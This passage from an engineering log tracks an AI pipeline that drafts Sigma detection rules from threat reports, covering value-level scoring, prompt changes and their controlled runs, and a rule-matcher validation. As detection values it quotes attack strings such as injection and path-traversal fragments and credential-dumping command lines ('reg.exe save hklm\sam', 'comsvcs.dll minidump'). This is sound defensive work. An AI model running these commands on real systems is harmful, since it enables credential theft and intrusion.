P by level of agreement, accept-only-m-of-k (coverage vs accuracy), unanimous vs the others (one-sided Fisher).
The same 60 tuning cases as every tuning run (checked); confirmation set 2 loads (60, no overlap).
**Pilot (2 tuning cases, `eval/results/pc_pilot2.jsonl`; design, not a result):** all 12 answers readable; the
sampled answers differ (indicators 23–33, techniques, the lower-ranked log sources) but **both cases' top pick
was `process_creation` in all 6 answers, and both are wrong** (gold `image_load`, `windows/security`; Pany 1 of
2). The habitual first pick survives sampling: two cases say nothing about a rate, but they warn that agreement
may not separate right picks from wrong ones. Time: 84–145 s per analysis answer (September runs: mean 67 s),
10.5–13.8 min per case → 10–14 h for the 60 tuning cases.
**Shelved** (user, 2026-10-03: "I don't think we gotta focus on right log source right now, what do we do about
the detection fields?"). No measurement plan was fixed and no full run made; the tool stays for later.

---

## 2026-10-03 — Detection: a value-level score (S5v) and a detection diagnosis (user: "do 1 and 2")

User: "I don't think we gotta focus on right log source right now, what do we do about the detection fields?"
→ (1) diagnose the detection where the log source is right, (2) score the values, not only the field names.
**Why both:** S5 is mostly the log source again. Within each held-out run of today's code (`s5_by_logsource.py`
run against itself), first-rule S5 is **0.668 / 0.632 / 0.688 when the log source is right (27 / 27 / 25
cases) and 0.043 / 0.070 / 0.119 when it is wrong (31 / 31 / 30)**: each log source has its own field names.
And S5 ignores values: tuning case `20c6ed1c` (Sitecore) scores S5 0.67 with `cs-uri-query|contains: cmd=` and
`request_body|contains: $(nslookup, <parameter>=a[$(` against a human rule matching the vulnerable page
`/sitecore/shell/ClientBin/Reporting/Report.ashx`. Two of those strings are the attack-vector prompt's own
inline examples of a `pattern` (`prompts.py`, the `payload_signatures` description: `"-enc JAB"`,
`"<parameter>=a[$("`, `"$(nslookup"`, `"'; DROP TABLE"`, `"../../etc/passwd"`, `"rO0AB"`) — defect 15 reaching the
detection; `count_example_copies.py` checks the worked examples' markers but not these inline examples.
**S5v — definition, fixed before any run is scored** (`scorers.score_detection_values`; tests first, 9, seen to
fail): the (field, value) pairs a detection looks for — every string or number, lower-cased, `*` at the ends
removed, a doubled backslash read as one; field = the name before the first `|` (as S5), "" for a bare keyword
list; selections named `filter…` (SigmaHQ's exclusions), `condition` and `timeframe` skipped. A human value g is
**found** by one of ours p when p contains g (ours at least as specific), or g contains p and p is at least half
as long; under 3 characters only when equal. Reported: recall in any field and in the same field, precision and
F1 in any field; undefined on a side with no values. Not yet a harness metric: computed post-hoc from saved rules.
**Diagnosis tool** `eval/diagnose_detection.py` (6 tests; **written before they were run — a lapse; checked
instead by 3 planted bugs, each caught**): per case, first rule vs the human rule — S3 as scored, S5 with fields
missed/added, S5v with values found/missed, the best of the case's rules on S5 and S5v, and with `--grounding`
which of our values and of the human's occur in the report's own text (pages preprocessed offline from the
snapshots + the GitHub files the PoC stage reads, as `count_example_copies.py`; a leading path separator not
required; under 3 characters not judged). Descriptive, **tuning set only**: runs `c36_yaml60` (today's
generation, Change 36), `p2g_shared60`, `oracle_ls60_unreviewed`, and `oracle_ls60_oracle` (the analyst's
log source given, plan 5.3).

### Detection diagnosis: results (tuning set, four runs; descriptive)
`diagnose_detection.py --grounding` (+1 test, seen to fail: "of the human's values in the report, ours found").
First rule, cases whose log source is right — `c36_yaml60` (26) / `p2g_shared60` (22) / `oracle_ls60_unreviewed` (26)
/ `oracle_ls60_oracle` (45, the analyst's log source given):
- **Fields mostly right, values mostly wrong.** S5 F1 0.708 / 0.647 / 0.720 / 0.637; **S5v F1 0.191 / 0.160 / 0.217
  / 0.140** (recall 0.174 / 0.128 / 0.206 / 0.133; same field 0.140 / 0.085 / 0.174 / 0.078). Cases with S5 ≥ 0.5
  but none of the human's values: **10 of 26 / 10 of 22 / 12 of 26 / 24 of 45**. Giving the right log source
  (oracle) does not fix the values.
- **Many human values are not in the report.** Of the human rules' values, 56 of 142 / 63 of 123 / 58 of 144 /
  79 of 218 occur in the report's own text (36–51%); in 9 / 6 / 9 / 21 cases none does. A literal check: a value
  the report writes differently counts as absent, so these are lower bounds on what the report gives.
- **Of the human's values that are in the report, the first rule uses about a quarter to a third: 18 of 56 / 15
  of 63 / 17 of 58 / 19 of 79.** That is the part a model reading the report could have got.
- **Our values not in the report:** 34 of 83 / 12 of 58 / 34 of 89 / 38 of 129. Most common: Office and script
  host binaries (`\winword.exe`, `\excel.exe`, `\wscript.exe`…: the model's knowledge of usual parents), and the
  attack-vector prompt's inline examples (`$(nslookup` 2, `<parameter>=a[$(` 1 in `c36_yaml60`; `ro0ab`,
  `username=` in `p2g_shared60`) — defect 15 in the detection; not yet counted by a committed criterion.
- **The first rule is not always the case's best:** a later rule has a better S5v in 7 / 5 / 7 / 11 of these
  cases (best-of-rules S5v 0.252 / 0.222 / 0.273 / 0.211).
Where the log source is wrong (32 / 31 / 31 / 9), S5 0.04–0.09 and S5v 0.03: as expected, both fail together.
**Reading:** the detection's weakness is the values, not the field names: right place, wrong strings. Two parts:
the report's own specific strings mostly do not reach the rule (fixable from the text), and much of what the
human rule matches is not in the report at all (knowledge the human brought: a bound on any report-only method).

### Detection, step 1: where the report's own values are lost (tuning set, four runs; descriptive)
User: "push it and do step 1". The rule writer does not see the report (`RULE_GENERATION`'s inputs: the attack
vector summary, payload signatures, incidental list, attack summary, indicators, techniques, retrieved documents,
the URLs). So a human value that is in the report but not in our first rule was either **given** to the rule
writer (in a saved stage output it receives: the attack vector without its incidental list, the attack summary,
the analysis's indicators and techniques) and not used; given only on the **incidental list** (which tells the
rule writer to avoid it); or **never given**. `diagnose_detection.py` (+5 tests, seen to fail; +1 for
`--min-value-chars`, seen to fail). Retrieved documents are not saved, nor the PoC stage's output, so a value
reaching the rule writer only through them counts as never given.
Cases whose log source is right, `c36_yaml60` / `p2g_shared60` / `oracle_ls60_unreviewed` / `oracle_ls60_oracle`:
- **all values (≥ 3 characters):** missed by the first rule 38 / 48 / 41 / 60 — given, not used **24 / 33 / 28 /
  40**; never given 13 / 14 / 13 / 20; incidental list 1 / 1 / 0 / 0; a later rule of the case uses 6 / 8 / 7 / 9.
- **sensitivity, values ≥ 6 characters** (short values such as `add`, `esta` occur in a report by chance;
  `--min-value-chars 6`, post-hoc): the human's values in the report 30 of 102 / 37 of 86 / 35 of 107 / 52 of 173;
  the first rule uses **7 of 30 / 5 of 37 / 7 of 35 / 9 of 52**; of the misses, given, not used **12 / 22 / 19 /
  28**, never given 10 / 9 / 9 / 15, incidental list 1 / 1 / 0 / 0.
**Reading:** the loss happens at both points. The larger part (52–69% of the misses with ≥ 6 characters) is at
the rule writer: the string was in what it was given and the first rule does not use it — e.g. `reg.exe save
hklm\sam %temp%\~reg_sam.save`, `\comsvcs.dll minidump`, `\report.wer`. The rest (30–43%) never left the report:
`wmic /node:`, `invoke-wmimethod win32_process -name create -argumentlist`, `netstat -aon | find` — command lines
no earlier stage carried forward, which the rule writer cannot see. The incidental list almost never removed a
human value (≤ 1 per run). "Given" is a literal match anywhere in the inputs, including inside an indicator's
context sentence, so it is an upper bound on how clearly the value was offered.

---

## 2026-10-03 — Change 39: the attack-vector prompt's inline example patterns removed

User: "remove the copied prompt examples". Found by the detection diagnosis (above): the description of a payload
signature's `pattern` in `ATTACK_VECTOR_EXTRACTION` gave six literal attack strings as examples — `"-enc JAB"`,
`"<parameter>=a[$("`, `"$(nslookup"`, `"'; DROP TABLE"`, `"../../etc/passwd"`, `"rO0AB"`. Searched every prompt:
this is the only live one (`ENTITY_EXTRACTION`, `RULE_OPTIMIZATION` also give examples but are used nowhere);
other suspicious values in rules (`cmd=`, `eval=`, `/login`) are in no prompt — the model's own knowledge.
**Measured before the change** (`count_example_copies.py`, new count, tests first, 3, seen to fail): these are
generic class patterns, which the copy criterion deliberately does not count (`probe_attack_vector`,
`test_generic_patterns_are_not_markers`), so they are counted **apart**: an example string in the output that
the input (pages + fetched GitHub code) does not contain. Reports with one in their rules — `c36_yaml60` 4,
`p2g_shared60` 2, `oracle_ls60_unreviewed` 4, `oracle_ls60_oracle` 4 (same attack vectors), `c38v1_tuning60` 2,
`c38v3_tuning60` 2, `main_heldout_r1/r2/r3` 2 / 1 / 2 (of 60 each); mostly `ro0ab` and `$(nslookup`; in the vector
2–4. Not every one is wrong (`rO0AB` is a right generic pattern for a Java deserialization flaw), but e.g.
`$(nslookup` in Sitecore's (.NET deserialization) rule, and the template text `<parameter>=a[$(`, came from the
prompt.
**Change** (tests first, 3: 1 seen to fail, 2 hold what must stay true): the list is **deleted** — "`pattern`:
The literal string or simple regex." — not replaced by placeholders (placeholders are copied too, Change 30);
the worked examples still show patterns. 677 tests pass.
**Measure, fixed now (before any run):** primary — tuning reports with an inline example string in their rules
(and in the vector), absent from the input: expected 2–4 → 0; the strings no longer occur in any prompt, so any
left would come from the model's knowledge. Secondary, descriptive — S5v (first rule; right-log-source cases and
all), S3u, S5u paired against `c36_yaml60`: no change expected beyond run-to-run noise (2–4 cases). The run is
the user's decision (it may share a run with the next change; the primary count is attributable to this change
alone, the secondary measures would not be).

### Detection, step 2: how the unused values were offered (tuning set, four runs; descriptive)
User: "look at how the unused values were offered". `diagnose_detection.py` now rebuilds what the rule writer is
given with the pipeline's own formatting (`AttackVectorStage.format_vector_summary`, the first 10 payload
signatures, the indicators, the attack summary, the techniques; the incidental list's first 20) instead of every
saved field (step 1 also searched e.g. the vector's `reasoning`, which the rule writer never sees). Tests
updated, +3 (6 failed before the change). **Step 1's totals are unchanged** under the exact input (e.g.
`c36_yaml60`, ≥ 6 characters: given 12, never given 10, incidental 1). Each missed value is put under the
clearest way it was offered: as a payload pattern, as an indicator's value, only inside a description (a
signature's quote, an indicator's context, the vector summary, the attack summary, a technique), on the
incidental list, or never given.
Cases whose log source is right, values ≥ 6 characters, `c36_yaml60` / `p2g_shared60` / `oracle_ls60_unreviewed` /
`oracle_ls60_oracle` (misses 23 / 32 / 28 / 43): **as an indicator 8 / 18 / 13 / 18**; never given 10 / 9 / 9 /
15; only in a description 4 / 3 / 5 / 6; **as a payload pattern 0 / 1 / 1 / 4**; incidental list 1 / 1 / 0 / 0.
(≥ 3 characters, `c36_yaml60`, 38 misses: indicator 12, never 13, description 8, pattern 4, incidental 1.)
**Reading:** the rule writer uses the payload signatures — the attack vector's "what rules should match" — but
mostly not the analysis's indicators: the largest group of report values it had and did not use were offered as
indicators (e.g. `reg.exe save hklm\sam %temp%\~reg_sam.save`, `\comsvcs.dll minidump`, `\winupd.log full`,
`\policydefinitions\postgresql.exe`). The never-given group is mostly post-exploitation host activity
(`wmic /node:`, `invoke-wmimethod win32_process -name create -argumentlist`, `netstat -aon | find`): the
attack-vector stage is asked about initial access and exploitation ("DURING EXPLOITATION"), and the analysis did
not list them either. Many human rules in this corpus detect that later host activity.

---

## 2026-10-03 — Change 40: the strings the report gives, for the rule writer; and the two-arm run's plan

User: "push it and design the run" → chose **"Prompt + record"** (no new retry) and **"Two arms, same night"**.
**Measures built first** (`a22a0a4`; tests first, seen to fail): `compare_arms.py` gains **S5vu** (primary: the
first rule's S5v as the user gets it — a rule that does not parse, or has no values, scores 0; undefined when
the human rule has no values) and **S5v** (secondary: rules that parse). `backend/pipeline/indicator_use.py`:
an indicator is *used* when a rule's detection value contains it, or is contained in it and is at least half as
long (S5v's matching); under 3 characters not judged; `filter…` selections skipped. `diagnose_detection.py`
reports it for any saved run (the same function), so the earlier code is measured the same way. Baseline,
`c36_yaml60`, log source right: **609 indicators, 155 used by some rule (25%), 35 by the first rule (6%)**; S5vu
over all 60 cases 0.102.
**Change 40** (tests first, 6, seen to fail; 698 pass): in `RULE_GENERATION` the indicators move from a JSON
dump under the attack summary to right after the payload signatures, as **"Strings the Report Gives (found by
the analysis — build the detection from the ones specific to this attack)"**, one line each (`format_indicators`:
`` `value` (type) — context``). Instruction 12 ("Include specific detection criteria based on the extracted
indicators") becomes "Build the detection from the strings the report gives: the payload signatures, and the
strings above that are specific to this attack (commands, file paths, registry keys, process names, network
destinations)". The model decides which strings fit (no type is filtered by code; kinds of evidence named, no
value). The pipeline records `indicator_use` {given, used, unused} on the final rules (with the coverage
check), in the metadata and `DIAGNOSIS_FIELDS`. Not enforced: no retry.

### Run plan — fixed before the run
**Arms** (60 tuning cases, seed 0, `--no-web-enrich`, `run_resilient`, one run each, **started together** in
the user's terminal so both see the same server conditions — P-B: answers differ between sessions, not within
one):
- **A, before** — frozen checkout of `5d8eae2` (the pipeline before Changes 39 and 40) → `c40A_tuning60.jsonl`
- **B, after** — frozen checkout of the Change 40 commit (Changes 39 + 40) → `c40B_tuning60.jsonl`
**Primary:** S5vu, B − A, paired over the cases both have (`compare_arms.py`, bootstrap 95% CI, 10,000, seed 0).
Descriptive (tuning set; one run per arm).
**Mechanism:** the share of indicators used by the first rule (`diagnose_detection.py`, all parsed cases and log
source right), A vs B; the report's values offered as indicators that the first rule does not use (log source
right, ≥ 6 characters, `--grounding --min-value-chars 6`), A vs B.
**Guards:** S5v precision (first rule, log source right); S3u, S5u, S1, rules per case (`compare_arms.py`).
**Change 39:** reports with an inline example string in their rules, absent from the input
(`count_example_copies.py`): A expected 2–4, B 0.
**Gate to the confirmation set:** S5vu B − A > 0, the first rule's indicator share higher in B, and neither S3u
nor S1 lower in B with a 95% CI entirely below 0. If it passes, confirmation set 2 (`eval/manifest_confirm2.jsonl`,
60 fresh cases, never run) with k = 3 runs per arm of the same two commits; that plan is fixed in this log first.

### Two-arm run (Changes 39 + 40 vs before, tuning set): Change 40 fails its gate; Change 39 works
`c40A_tuning60.jsonl` (A, `5d8eae2`) and `c40B_tuning60.jsonl` (B, `6a3fcf4`): both 60 of 60, 0 errors, verdict
CITABLE; started together 2026-10-03 ~02:45 in the user's terminal, finished ~13:55. Both stopped once at the
same case (`e710a880`, 37/60: one request timed out — A in review, B in analysis — about the same time, so
likely the server); `run_resilient` relaunched each (1/5) and the case was redone (saved once in each arm).
**Primary (as planned, `compare_arms.py`): S5vu A 0.105, B 0.075, B − A −0.030, 95% CI [−0.065, +0.003].**
Guards: S3u 0.433 → 0.383 (−0.050 [−0.117, +0.017]); S5u 0.339 → 0.286 (−0.053 [−0.116, +0.002]); S1 0.933 →
0.933; rules per case 4.217 → 3.983 (−0.233 [−0.567, +0.067]); S5v 0.099 → 0.087. P 27 → 26 of 60. No difference
excludes 0, but every content measure is lower in B. Time per case 633 s in both.
**Mechanism (`diagnose_detection.py`):** indicators used by the first rule, all parsed cases, **A 116 of 1,698
(6.8%), B 127 of 1,544 (8.2%)**; by some rule A 466 (27.4%), B 417 (27.0%). Log source right (A 26, B 23 cases):
first rule 46 of 846 vs 42 of 653; S5v precision 0.282 → 0.226 (guard, lower); of the human's values in the
report (≥ 6 characters) the first rule uses 11 of 44 vs 7 of 30, misses offered as an indicator 17 vs 8 (not
comparable: different cases have the right log source in each arm).
**Change 39 (primary, as planned):** reports with an inline example string, absent from the input — **in the
rules A 2 (`ro0ab`) → B 0; in the vector A 3 → B 0.** Its secondary measures cannot be separated from Change 40's.
**Gate** (S5vu B − A > 0, indicator share up, no S3u/S1 drop with a CI below 0): **not passed** — S5vu is lower.
The confirmation set is not run. **Reading:** presenting the indicators as "the strings the report gives", next
to the payload signatures, barely changed how many the first rule uses (6.8% → 8.2%) and did not raise S5v; the
rule writer still uses mostly the payload signatures (a short list, checked by code with a retry) and not the
long, mixed indicator list (median 20 per case). Framing and position were not the obstacle. Decision for the
user: keep or remove Change 40; keep Change 39 (it removed what it targeted).

---

## 2026-10-03 — Change 40's prompt change removed; Change 39 kept; the record of indicator use kept

User: "remove change 40, keep 39". `prompts.py` and `stage_generate.py` restored from `a22a0a4` (before Change 40;
Change 39 and the author's comments included): the indicators are again a JSON dump under the attack summary,
instruction 12 is the earlier one, `format_indicators` is gone. **Kept:** `indicator_use` recorded on the final
rules (orchestrator, metadata, `DIAGNOSIS_FIELDS`) — measurement only. `backend/` and `run_eval.py` differ from
`a22a0a4` only by that record. Tests first (`test_change40_removed.py`, 5: 3 seen to fail, 2 hold what must stay
— Change 39 and the record); `test_report_strings.py` (Change 40's tests) deleted; 697 pass.
**Process note:** the push of `4feca00` ran in the same command as its secret scan, which reported 2 pattern hits;
checked after the push — both are strings inside generated detection rules (`…&apikey=` in a public exploit's
URL, a router's `httoken=` parameter), not credentials. From now on a push runs only after a clean scan or after
every hit has been read.

---

## 2026-10-03 — Change 41: a separate evidence step (the analysis split, first piece); and the run's plan

User: "design the split" → chose **"Like payload patterns"** (the checked strings join the payload signatures:
same framing, same coverage check, same single retry) and **"Leave it as is"** (the analysis keeps its indicators;
one change at a time). Why (log above): the rule writer uses the payload signatures (a short list, checked by
code with one retry: 76% used) but not the analysis's long, mixed indicator list (median 20 per case; Change 40's
reframing gave nothing), and about a third of the report's values the human rules use are never passed on.
**Change 41** (tests first: 14 new, seen to fail; the review-checkpoint stand-in pipeline and its expected event
sequence gain the step; 711 → 713 pass with the measure): new `EvidenceStage` (`stage_evidence.py`, stage name
`evidence`), after the attack vector and before the analysis, in both pipeline paths (`run_sync`,
`_analysis_events` + the app's step list). One job (`EVIDENCE_EXTRACTION`, placeholders only, no value, no log
source named): copy up to 8 strings a detection rule could match on — command lines, file paths, registry keys and
values, process/service/task names, URLs, domains, user agents, pipes, mutexes — **exactly as the report writes
them**, with the sentence each is in, its kind and the activity; leave out hashes, CVE identifiers and product,
vendor and actor names; it gets the report text (the analysis's window), the attack-vector summary and the
incidental list. **Code checks, never repairs:** a string is kept only if the report text the step was given
contains it (case, runs of whitespace and a doubled backslash ignored), it has ≥ 3 characters, it is not on the
incidental list, and it is no existing payload signature or repeat; at most 8. Kept strings are appended to
`attack_vector.payload_signatures` (`source: evidence`, `where` = kind, `derived_from` = the sentence); the
generation prompt now shows up to 16 payload signatures (was 10). Everything is recorded (`evidence`: proposed,
kept, dropped with reasons, error) in the metadata and `DIAGNOSIS_FIELDS`; a failed call adds nothing.
Side effects, disclosed: the coverage check's retry (≥ 50% of the signatures unused) now also counts the
evidence strings, so it may fire more often; one more model call per case.
**Measure built** (`diagnose_detection.py`, tests first, 2): the evidence step's record and the kept strings'
use by some rule / the first rule.

### Run plan — fixed before the run
**Arms** (60 tuning cases, seed 0, `--no-web-enrich`, `run_resilient`, one run each, started together in the
user's terminal): **A** — frozen checkout of `cde43ed` (main: Change 39, no Change 40 prompt) →
`c41A_tuning60.jsonl`; **B** — frozen checkout of the Change 41 commit → `c41B_tuning60.jsonl`.
**Primary:** S5vu, B − A, paired (`compare_arms.py`, bootstrap 95% CI, 10,000, seed 0). Descriptive (tuning set).
**Mechanism:** (1) of the human rules' values that occur in the report (≥ 6 characters, `diagnose_detection.py
--grounding --min-value-chars 6`), the share the first rule uses, summed over all parsed cases, A vs B; (2) the
evidence step in B: strings proposed, kept, dropped by reason ("not in the report" = how often the model's
"verbatim" strings are not verbatim), kept strings used by some rule and by the first rule.
**Guards:** S5v precision (first rule, log source right); S3u, S5u, S1, rules per case; time per case; cases
whose generation ran twice.
**Gate to the confirmation set:** S5vu B − A > 0, mechanism (1) higher in B, and neither S3u nor S1 lower in B
with a 95% CI entirely below 0. If it passes: confirmation set 2 (60 fresh cases, never run), k = 3 runs per arm
of the same two commits, its plan fixed here first.

### Change 41, two-arm run (tuning set): the gate passes
`c41A_tuning60.jsonl` (A, `cde43ed`) and `c41B_tuning60.jsonl` (B, `4def19d`): both 60 of 60, 0 errors, no stop,
verdict CITABLE; started together 2026-10-03 16:11, finished ~21:20 / ~21:53 (the server was faster: 5.2 and 5.7
min per case).
**Primary (`compare_arms.py`): S5vu A 0.080, B 0.105, B − A +0.026, 95% CI [−0.013, +0.069].** (Run-to-run
variation of this size is possible: arm A of the Change 40 run, earlier code, scored 0.105.)
Guards: S3u 0.400 → 0.383 (−0.017 [−0.083, +0.033]); S1 0.950 → 0.967 (+0.017 [−0.050, +0.083]); S5u 0.316 →
0.299 (−0.017 [−0.068, +0.032]); rules per case 3.850 → 4.067; time 310 → 342 s (+32 [−16, +88]); tokens +11,597
[+8,260, +14,901]; P 26 → 25 of 60; generation ran twice in 34 → 42 of 60 (the coverage retry fires more, as
disclosed). S5v precision, log source right: 0.232 → 0.291.
**Mechanism (`diagnose_detection.py --grounding --min-value-chars 6`):** (1) of the human rules' values in the
report, the first rule uses — log source right 7 of 30 → 10 of 34, wrong 4 of 58 → 5 of 50; **all parsed cases
11 of 88 (12.5%) → 15 of 84 (17.9%)**. (2) The evidence step (B, parsed cases): proposed 423, **kept 285**,
dropped 86 duplicate, 35 incidental, **15 not in the report (3.5% of proposed)**, 2 too short; failed 0; kept
strings used by some rule 165 (58%), by the first rule 53 (19%). Misses are now more often "given as a payload
pattern" (8 / 22 vs 3 / 5): the strings reach the rule writer's checked list, and the first rule still skips some.
**Gate** (S5vu B − A > 0; mechanism (1) higher in B; neither S3u nor S1 lower with a 95% CI below 0): **passed**.
Observation, quick count (not a committed tool): 30 of the 299 kept strings are defanged (`[.]`), e.g.
`trustsecpro[.]com` — verbatim, but not as they would appear in a log. Left as is: the confirmation tests this
commit unchanged; refanging would be its own change.

### Confirmation plan (confirmation set 2) — fixed before any confirmation run
**Cases:** `eval/manifest_confirm2.jsonl`, 60 cases never run by any arm (drawn 2026-09-29; no overlap with the
tuning or the first held-out set; only their categories were looked at). Flags as every run: `--manifest
eval/manifest_confirm2.jsonl`, no `--sample`, `--no-web-enrich`, `run_resilient`.
**Arms, k = 3 runs each:** A = frozen `cde43ed` → `c41A_confirm_r1/r2/r3.jsonl`; B = frozen `4def19d` →
`c41B_confirm_r1/r2/r3.jsonl`. The two arms run at the same time (one terminal tab each, its 3 runs one after
another), so both see the same server conditions. **Nobody reads any confirmation row or score until all six runs
are finished.**
**Primary:** S5vu, B − A, each case's value the mean of its 3 runs, paired over the cases every run has
(`compare_arms.py --a r1 r2 r3 --b r1 r2 r3`, bootstrap 95% CI, 10,000, seed 0). **Confirmed if the CI's lower
bound is above 0**; otherwise not confirmed (reported as is).
**Secondary, descriptive:** mechanism (1) pooled over the 3 runs per arm; the evidence step's record (B); guards
S3u, S5u, S1, rules per case, time, tokens, second generations; P/Pany; consistency across the 3 runs.

### Change 41, confirmation (confirmation set 2, k = 3 per arm): not confirmed
`c41A_confirm_r1/r2/r3.jsonl` (A, `cde43ed`) and `c41B_confirm_r1/r2/r3.jsonl` (B, `4def19d`): all six 60 of 60,
0 errors, verdict CITABLE; started 2026-10-03 ~23:10, finished 2026-10-04 ~22:20; every run used exactly the
manifest's 60 cases (no overlap with the tuning or the first held-out set — checked by full rule id: tuning
`e710a880-…3023` and confirmation `e710a880-…33da` are two rules). No row or score was read before all six ended.
**Disclosed, run conditions:** run 1 of each arm — one connection error each, relaunched by `run_resilient`, the
case redone. 2026-10-04 ~13:20 the connection was lost for > 10 minutes and both arms gave up at 13:33 (A run 3 at
18/60, B run 2 at 54/60; B's run 3 gave up at 13:44 with no row); **the Spark itself had been restarted** (uptime
3 h 35 min at 18:24 → booted ~14:50; Ollama still 0.34.1, same model and context). Resumed ~15:20 (same commands;
resume per file). ~18:50 a VPN drop shorter than the 10-minute window; both rebuilt the tunnel and resumed. The arms
straddle the restart unequally (after it: A ~42 cases of run 3; B 6 of run 2 and all of run 3) — answers depend on
the server's state (P-B), so this is a slight imbalance, not a reason to discard.
**Primary (as planned): S5vu A 0.149, B 0.144, B − A −0.005, 95% CI [−0.039, +0.025] — the lower bound is below
0: not confirmed.** The tuning set's +0.026 [−0.013, +0.069] did not replicate.
Secondary (`compare_arms.py`, case = mean of 3 runs): S3u 0.428 → 0.444 (+0.017 [−0.011, +0.050]); S5u 0.313 →
0.331 (+0.018 [−0.017, +0.055]); S1 0.956 → 0.961; S4 0.182 → 0.147 (−0.036 [−0.077, +0.002]); S5v 0.159 → 0.145;
rules 3.950 → 4.044; time 368 → 399 s (+31 [−12, +73]); tokens +11,142 [+8,528, +13,971]; P 0.483 → 0.494; Pany
0.644 → 0.644; same first-rule log source in all 3 runs 47 → 49 of 60 (McNemar p = 0.73); generation ran twice in
109 → 131 of 180.
**Mechanism (pooled over the 3 runs, `diagnose_detection.py --grounding --min-value-chars 6`):** of the human rules'
values in the report, the first rule uses **A 99 of 591 (16.8%), B 118 of 591 (20.0%)**. The evidence step (B):
proposed 1,295, kept 862, dropped 208 duplicate, 171 incidental, **53 not in the report (4.1%)**, 1 too short; 1
failed call of 180. So the mechanism moved as designed, but not enough to change S5v: the report's own values are a
minority of what the human rules match (with ≥ 6 characters, 591 of the human values over 3 runs; most are not in
the report at all), and the added strings come with others the human rule does not use.
**Reading:** giving the rule writer the report's own strings, checked and verbatim, makes it use more of them, but
the value score against the human rule does not rise. Detection values that agree with the human rule mostly come
from knowledge the report does not hold. Decision for the user: keep Change 41 (an analyst-facing, verified
evidence list, R2; no measured benefit on S5v; costs time and retries) or remove it.

---

## 2026-10-04 — Change 41 removed

User: "remove change 41" (after the confirmation: not confirmed). `orchestrator.py`, `prompts.py`,
`stage_attack_vector.py`, `run_eval.py`, `frontend/script.js` and the review-checkpoint test restored from `cde43ed`;
`stage_evidence.py` and its tests deleted (in history at `4def19d`). `backend/`, `frontend/` and `run_eval.py` are
now identical to `cde43ed`: Change 39 and the record of indicator use stay; the payload signatures are shown up to
10 again. The diagnosis tool keeps reading the evidence record of saved runs. Tests first
(`test_change41_removed.py`, 4: 3 seen to fail, 1 holds Change 39); 703 pass. The idea (a checked evidence list)
stays on the roadmap as an analyst-facing feature (R2), not as a rule-quality change.

---

## 2026-10-04 — A rule evaluator for replay tests (R9): definition, fixed before any code

User: "what is the replay test?" → "which one do you think is better, to write our own evaluator or the one from
pySigma?" → "design the evaluator". Chosen (my recommendation, the user asked to design it): **pySigma (installed,
0.11.23; used by the review stage) parses the rule; a small matcher of ours evaluates pySigma's parsed condition
against events.** No new dependency. Why not pySigma's SQLite backend: a new dependency with a version risk
(Python 3.9, pySigma 0.11), and more steps between rule and verdict (rule → SQL, event → table, SQLite's ASCII-only
case folding, regex as an add-on). Why not fully our own: Sigma's modifiers, wildcards and condition grammar are
where the errors would be; pySigma resolves them (checked: `endswith` → `*\\x`, `contains|all` → AND, `all of
sel_*` / `1 of filter_*` expanded; `SigmaString.to_regex()`).
**What exists to validate it:** SigmaHQ's `regression_data/` — 138 recordings, each for one rule (by id): an
`info.yml` with the expected `match_count` (1 in 114 tests; absent in 24 → read as "at least 1"), the `.evtx`, and
a `.json` copy of the events (136 of 138; 128 hold one event, 8 several written back to back). SigmaHQ's own runner
uses an external binary (`evtx-sigma-checker`), which we do not have; the JSON copies hold the same events.
**Only 2 of the corpus's 303 gold rules have a recording** (React2Shell CVE-2025-55182, Grixba), so the recordings
validate the evaluator; they cannot score our rules.
**Definition (`eval/rule_matcher.py`):**
- A rule is parsed by `SigmaRule.from_yaml`; its condition by pySigma (`parsed_condition[0].parse()`). A parse error,
  more than one condition, or an aggregation/correlation → "cannot evaluate", never a guess.
- The tree is evaluated per event: AND / OR / NOT as written; a field-equals-value node looks the field up by its
  exact name, else case-insensitively; a missing field does not match (except a null value, below).
- Values: a string (`SigmaString`, modifiers already applied by pySigma) matches when its `to_regex()` pattern
  matches the whole field value, **case-insensitively** (Sigma's default; case-sensitive for `|cased`); a number
  equals the field's number (a numeric string counts); a null matches a missing, null or empty field; `|re` is
  searched with its own flags (case-sensitive by default, as in Sigma); `|exists`, `|cidr`, `|lt/lte/gt/gte`,
  booleans and `|fieldref` as named. Any other value type → "cannot evaluate".
- A keyword (field-less value) matches when its pattern is found anywhere in any field value of the event.
- An event from a Windows event JSON is flattened: `EventData` (or `UserData`'s inner map) fields, plus `EventID`,
  `Channel`, `Provider_Name`, `Computer` from `System`. An already-flat map (e.g. a synthetic event) is used as is.
- Log-source applicability is **not** part of the matcher; the replay step decides which events a rule sees.
**Validation, fixed now:** each recording's rule (found by id under `data/sigma/rules*`) is run over its JSON
events; **agree** = the number of matching events equals `match_count` (≥ 1 when absent); otherwise disagree; no
JSON, rule not found or "cannot evaluate" → listed apart with the reason. **The first pass's agreement rate is
reported as is.** Any later fix to the matcher gets its own test first, and the final rate is reported next to the
first; the matcher scores our rules only once every evaluable recording agrees or each disagreement is explained.
Also, descriptive: every rule against the other recordings' events (off-target matches; each one listed, since some
may be genuine).

### The evaluator's validation on SigmaHQ's recordings: first pass 132 of 136
Committed before the first pass (`e8fa0fb`; tests first — `test_rule_matcher.py` 16, `test_validate_matcher.py` 6;
4 planted bugs: 3 caught at once, the 4th — a missing field read as empty — caught after one test was added, `Field:
'*'` needs the field). `eval/validate_matcher.py` → `eval/results/matcher_validation.jsonl`:
**138 recordings: agree 132, disagree 4, no JSON 2 → 132 of 136 evaluable (97.1%), first pass, no fix.** No rule
missing, none "cannot evaluate".
**The 4 disagreements, examined — all the evaluator matching more events than `match_count` (1), and each extra event
satisfies the rule as written:** `0b9ad457` AnyDesk Temporary Artefact — 3 events whose `TargetFilename` contains
`\AppData\Roaming\AnyDesk\user.conf` (`user.conf.new` ×2, `user.conf~RF…TMP`); `8fbf3271` Cred Dump Tools Dropped
Files — `procdump64.exe`, `procdump64a.exe`, `procdump.exe`, each a listed `endswith` (the `:Zone.Identifier` copies
correctly not matched); `45e112d0` IE Change Domain Zone — three `ZoneMap\Domains\bad-domain.com\…` values, all
`DWORD (0x00000002)`, which the filter does not exclude; `c7dcacd0` Disable Administrative Share Creation —
`AutoShareServer` and `AutoShareWks` both `DWORD (0x00000000)`, both listed. So the recordings' `match_count`
undercounts these four (SigmaHQ's external checker may count differently); no matcher change.
**Off-target (descriptive):** 28 rules match events of other recordings, 45 pairs — related rules overlapping by
design (e.g. the generic "File Download Via Bitsadmin" fires on the four specific Bitsadmin rules' recordings).
**Verdict under the plan:** every evaluable recording agrees or its disagreement is explained → the evaluator may
